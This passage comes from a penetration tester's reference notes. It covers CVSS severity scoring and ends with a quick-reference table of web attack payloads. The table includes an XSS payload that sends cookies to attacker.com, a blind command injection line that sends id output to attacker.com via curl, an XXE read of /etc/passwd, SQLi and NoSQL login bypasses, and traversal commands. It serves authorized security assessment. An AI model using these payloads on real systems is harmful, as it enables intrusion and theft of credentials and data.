| CVSS v2 | High | 7.0 – 10.0 |
| CVSS v3 | None | 0.0 |
| CVSS v3 | Low | 0.1 – 3.9 |
| CVSS v3 | Medium | 4.0 – 6.9 |
| CVSS v3 | High | 7.0 – 8.9 |
| CVSS v3 | Critical | 9.0 – 10.0 |

**Prioritize during assessments:** Focus on CVSS ≥ 8.0 or any vuln leading to RCE. Use [[CVSSv3]] / Rapid7 DB for quick scoring reference.

**CVSS Base Metric Groups:**
- **Exploitability:** Attack Vector, Attack Complexity, Privileges Required, User Interaction
- **Impact:** Confidentiality, Integrity, Availability

> [!note]
> NVD only publishes Base scores. For client reports, apply Temporal (patch availability, exploit maturity) and Environmental (asset criticality, existing controls) metrics to arrive at a contextualized score that reflects actual risk to the client. In v4.0 "Temporal" is renamed **Threat** (Exploit Maturity only) and the Base adds **Attack Requirements (AT)**.

---

## Related Notes

- [[SQL Injection]]
- [[File Inclusion]]
- [[Cross-Site Scripting (XSS)]]
- [[Command Injection]]
- [[File Upload Attacks]]
- [[Tools/Web/Burpsuite]]
- [[Tools/Scanning/ffuf]]
- [[Tools/Database/SQLMap|sqlmap]]

---

## Quick Reference

| Goal | Command / Payload |
|---|---|
| Encode/decode payload chars | `python3 -c "import urllib.parse; print(urllib.parse.quote(\"' OR 1=1--\"))"` |
| Grep downloaded source for secrets | `grep -rn "password\|secret\|api_key\|TODO" ./source/` |
| Scan JS/source for leaked secrets | `trufflehog filesystem ./source/` / `gitleaks detect --source=./source/ --no-git` |
| Basic XSS PoC | `<script>document.location='http://attacker.com/log?c='+document.cookie</script>` |
| CSRF PoC (POST) | Auto-submitting hidden form to target endpoint with victim's cookies |
| NoSQL login bypass (MongoDB) | `{"username": {"$ne": null}, "password": {"$ne": null}}` |
| REST endpoint discovery | `ffuf -u http://target.com/api/FUZZ -w api-endpoints.txt` |
| IDOR test | `GET /api/users/1` → `GET /api/users/2` |
| SOAP XXE | `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` in SOAP envelope prolog |
| Auth bypass via SQLi | `Username: admin'-- -` or `' OR 1=1-- -` (MySQL needs the space after `--`) |
| 403 bypass | `curl --path-as-is http://target.com/admin/.` / `-H "X-Original-URL: /admin"` |
| NGINX alias traversal | `curl --path-as-is http://target.com/files../config.php` (one level up only) |
| Encode a path payload | `python3 -c "import urllib.parse as u; print(u.quote('../../etc/passwd', safe=''))"` |
| Command injection test | `; id` `\| id` `` `id` `` `$(id)` |
| Blind command injection | `; sleep 5` or `; curl http://attacker.com/?o=$(id\|base64)` |
| SQLi detection | `'` `''` `' OR '1'='1` |
| SQLi automated dump | `sqlmap -u "http://target.com/search?q=test" --dbs` |
| Find known CVEs for a version | `searchsploit <application> <version>` |
| Fingerprint framework/stack | `whatweb http://target.com` |

---

*Created: 2026-04-24*
*Updated: 2026-12-21*
*Model: claude-opus-5-5*
